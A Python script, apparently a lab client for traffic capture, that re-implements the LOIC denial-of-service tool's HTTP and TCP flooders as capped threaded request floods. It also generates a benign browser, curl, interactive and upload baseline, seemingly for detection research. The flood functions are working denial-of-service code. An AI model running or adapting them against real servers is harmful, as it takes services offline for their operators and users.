"""LOIC lab client: re-implements the HTTP and TCP flooders of LOIC (NewEraCracker/LOIC, public domain) in Python.

Usage: loic.py <host> <mode>
  attack-http         HTTPFlooder (src/HTTPFlooder.cs + Functions.RandomHttpHeader, current master): a new TCP
                      connection per request, TCP_NODELAY, "GET / HTTP/1.1\r\nHost\r\nUser-Agent (random Firefox,
                      Functions.RandomUserAgent)\r\nAccept: */*\r\n\r\n", reads up to 128 bytes of the reply (Resp on).
                      10 threads (LOIC's default), 600 requests.
  attack-http-legacy  HTTPFlooder as first committed to NewEraCracker/LOIC (a4aa2b5, upstream 1.0.x): "GET /<subsite+
                      RandomString> HTTP/1.1\r\nHost: <host>\r\nUser-Agent: Mozilla/4.0 (compatible; MSIE 6.0;
                      Windows NT 5.0)\r\n\r\n", 300 requests.
  attack-tcp          XXPFlooder TCP (src/XXPFlooder.cs): 10 threads, each connects, then sends the message
                      "U dun goofed" (frmMain.cs default txtData) again and again with TCP_NODELAY and Delay 0
                      (Thread.Sleep(Delay + 1) = 1 ms); reconnects when the server closes. 3000 sends in total.
  attack-tcp-random   XXPFlooder TCP with "Append random chars" on: message + Functions.RandomString() (6 letters A-Z).
  benign              browser-like page loads (keep-alive, full headers), 15 curl-like requests spread over 15 s,
                      an interactive session of 40 short writes over 12 s, and one 200 kB upload.
Standard library only.
"""
import random
import socket
import string
import sys
import threading
import time

host, mode = sys.argv[1], sys.argv[2]
PORT = 80
NTV = ["6.0", "6.1", "6.2", "6.3", "10.0"]
lock = threading.Lock()
counter = {"n": 0}


def rnd_ua():  # Functions.RandomUserAgent
    v = random.randint(36, 46)
    if random.random() >= 0.5:
        return "Mozilla/5.0 (Windows NT %s; WOW64; rv:%d.0) Gecko/20100101 Firefox/%d.0" % (random.choice(NTV), v, v)
    return "Mozilla/5.0 (Windows NT %s; rv:%d.0) Gecko/20100101 Firefox/%d.0" % (random.choice(NTV), v, v)


def rnd_str(n=6):  # Functions.RandomString
    return "".join(random.choice(string.ascii_uppercase) for _ in range(n))


def take(limit):
    with lock:
        if counter["n"] >= limit:
            return False
        counter["n"] += 1
        return True


def http_worker(limit, legacy):
    while take(limit):
        s = socket.socket()
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        s.settimeout(3)
        try:
            s.connect((host, PORT))
            if legacy:
                req = "GET /%s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.0)\r\n\r\n" % (rnd_str(), host)
            else:
                req = "GET / HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept: */*\r\n\r\n" % (host, rnd_ua())
            s.sendall(req.encode())
            s.recv(128)
        except OSError:
            pass
        finally:
            s.close()
        time.sleep(0.001)  # Thread.Sleep(Delay + 1), Delay 0


def tcp_worker(limit, rand):
    while counter["n"] < limit:
        s = socket.socket()
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        s.settimeout(3)
        try:
            s.connect((host, PORT))
            while take(limit):
                s.send(("U dun goofed" + (rnd_str() if rand else "")).encode())
                time.sleep(0.001)
        except OSError:
            pass
        finally:
            s.close()


def run_threads(target, *args):
    ts = [threading.Thread(target=target, args=args) for _ in range(10)]
    for t in ts:
        t.start()
    for t in ts:
        t.join()


def benign():
    hdr = ("GET {p} HTTP/1.1\r\nHost: {h}\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:58.0) Gecko/20100101 Firefox/58.0\r\n"
           "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\nAccept-Language: en-US,en;q=0.5\r\n"
           "Accept-Encoding: gzip, deflate\r\nConnection: keep-alive\r\nUpgrade-Insecure-Requests: 1\r\n\r\n")
    for _ in range(3):  # three page loads, each 6 objects on one keep-alive connection
        s = socket.create_connection((host, PORT), timeout=5)
        for p in ["/", "/style.css", "/app.js", "/logo.png", "/favicon.ico", "/news"]:
            s.sendall(hdr.format(p=p, h=host).encode())
            s.recv(4096)
            time.sleep(0.05)
        s.close()
        time.sleep(1)
    for _ in range(15):  # a monitoring script with curl's header set (Host, User-Agent, Accept), once a second
        s = socket.create_connection((host, PORT), timeout=5)
        s.sendall(("GET /health HTTP/1.1\r\nHost: %s\r\nUser-Agent: curl/8.5.0\r\nAccept: */*\r\n\r\n" % host).encode())
        s.recv(4096)
        s.close()
        time.sleep(1)
    s = socket.create_connection((host, PORT), timeout=5)  # interactive-like: 40 short writes over 12 s
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    s.sendall(b"POST /chat HTTP/1.1\r\nHost: %s\r\nContent-Length: 400\r\nContent-Type: text/plain\r\n\r\n" % host.encode())
    for i in range(40):
        s.send(b"key%07d\n" % i)
        time.sleep(0.3)
    s.recv(4096)
    s.close()
    body = b"x" * 200000  # one upload: large segments
    s = socket.create_connection((host, PORT), timeout=10)
    s.sendall(b"POST /upload HTTP/1.1\r\nHost: %s\r\nContent-Length: %d\r\nContent-Type: application/octet-stream\r\n\r\n" % (host.encode(), len(body)) + body)
    s.recv(4096)
    s.close()


time.sleep(2)  # let tcpdump start
if mode == "attack-http":
    run_threads(http_worker, 600, False)
elif mode == "attack-http-legacy":
    run_threads(http_worker, 300, True)
elif mode == "attack-tcp":
    run_threads(tcp_worker, 3000, False)
elif mode == "attack-tcp-random":
    run_threads(tcp_worker, 3000, True)
elif mode == "benign":
    benign()
else:
    sys.exit("Error: mode '%s' is not attack-http, attack-http-legacy, attack-tcp, attack-tcp-random or benign." % mode)
print("mode %s done, %d sends" % (mode, counter["n"]))
